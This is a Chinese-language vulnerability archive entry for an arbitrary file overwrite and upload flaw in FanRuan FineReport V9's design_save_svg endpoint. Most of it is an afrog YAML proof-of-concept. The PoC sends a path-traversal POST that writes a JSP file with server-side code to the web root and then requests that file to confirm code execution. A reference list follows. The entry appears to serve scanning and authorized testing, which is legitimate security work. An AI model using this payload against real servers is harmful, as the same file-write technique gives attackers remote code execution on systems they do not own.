---
title: 'fanruan-oa-v9-designsavevg-upload-file: 帆软报表 V9 design_save_svg 任意文件覆盖文件上传'
cve: ''
severity: 高危
type: ''
vendor: 帆软
product: 帆软FineReport报表
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/fanruan-oa-v9-designsavevg-upload-file.yaml
biupoc_url: https://poc.biu.life/ti/uGsd0b4h-7RxCs2grC1Xv9IIP_0bOR9Klm0pSNhg763BgDiJwa0lxiBFlfJA2payllmFAS7SkQmIF1ZlFpVf6Vi32ZBAxOjF7DOrsKlBjOGjSGrLQHaykL1GPxcnnx2e1tEMkLoHqGBzym8L0JvD913RzSWgYcM
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E5%B8%86%E8%BD%AF%E6%8A%A5%E8%A1%A8-V9-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%A6%86%E7%9B%96%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://zhuanlan.zhihu.com/p/692564202
- https://blog.csdn.net/lhh134/article/details/135605627
- https://rce.moe/2021/05/20/fanruanupload/
- https://www.saury.net/1443.html
- https://blog.hackall.cn/cverecurrent/926.html
- https://stack.chaitin.com/vuldb/detail/6f915c4d-fa4e-4f20-badc-4e7903f19313
- https://avd.aliyun.com/detail?id=AVD-2022-1113414
---

# fanruan-oa-v9-designsavevg-upload-file: 帆软报表 V9 design_save_svg 任意文件覆盖文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uGsd0b4h-7RxCs2grC1Xv9IIP_0bOR9Klm0pSNhg763BgDiJwa0lxiBFlfJA2payllmFAS7SkQmIF1ZlFpVf6Vi32ZBAxOjF7DOrsKlBjOGjSGrLQHaykL1GPxcnnx2e1tEMkLoHqGBzym8L0JvD913RzSWgYcM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：帆软FineReport报表
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

帆软 V9 存在任意文件覆盖，导致攻击者可以任意文件上传

## PoC

```yaml
id: fanruan-oa-v9-designsavevg-upload-file

info:
  name: 帆软报表 V9 design_save_svg 任意文件覆盖文件上传
  author: zan8in
  severity: critical
  description: |-
    帆软 V9 存在任意文件覆盖，导致攻击者可以任意文件上传
  tags: finereport,upload,file
  created: 2023/11/14

set:
  rand1: randomLowercase(12)
  r2: randomInt(100,999)
  r3: randomInt(100,999)
rules:
  r0:
    request:
      method: POST
      path: /WebReport/ReportServer?op=svginit&cmd=design_save_svg&filePath=chartmapsvg/../../../../WebReport/update.jsp
      headers:
        Content-Type: text/xml;charset=UTF-8
      body: |
        {"__CONTENT__":"<%out.print({{r2}} * {{r3}});new java.io.File(application.getRealPath(request.getServletPath())).delete();%>","__CHARSET__":"UTF-8"}
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /WebReport/update.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(string(r2*r3)))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_fanruan-oa-v9-designsavevg-upload-file-帆软报表-v9-design-save-svg-任意文件覆盖文件上传.yaml`](../../pocs/2025/2025_fanruan-oa-v9-designsavevg-upload-file-帆软报表-v9-design-save-svg-任意文件覆盖文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/fanruan-oa-v9-designsavevg-upload-file.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E5%B8%86%E8%BD%AF%E6%8A%A5%E8%A1%A8-V9-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%A6%86%E7%9B%96%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://zhuanlan.zhihu.com/p/692564202
- https://blog.csdn.net/lhh134/article/details/135605627
- https://rce.moe/2021/05/20/fanruanupload/
- https://www.saury.net/1443.html
- https://blog.hackall.cn/cverecurrent/926.html
- https://stack.chaitin.com/vuldb/detail/6f915c4d-fa4e-4f20-badc-4e7903f19313
- https://avd.aliyun.com/detail?id=AVD-2022-1113414
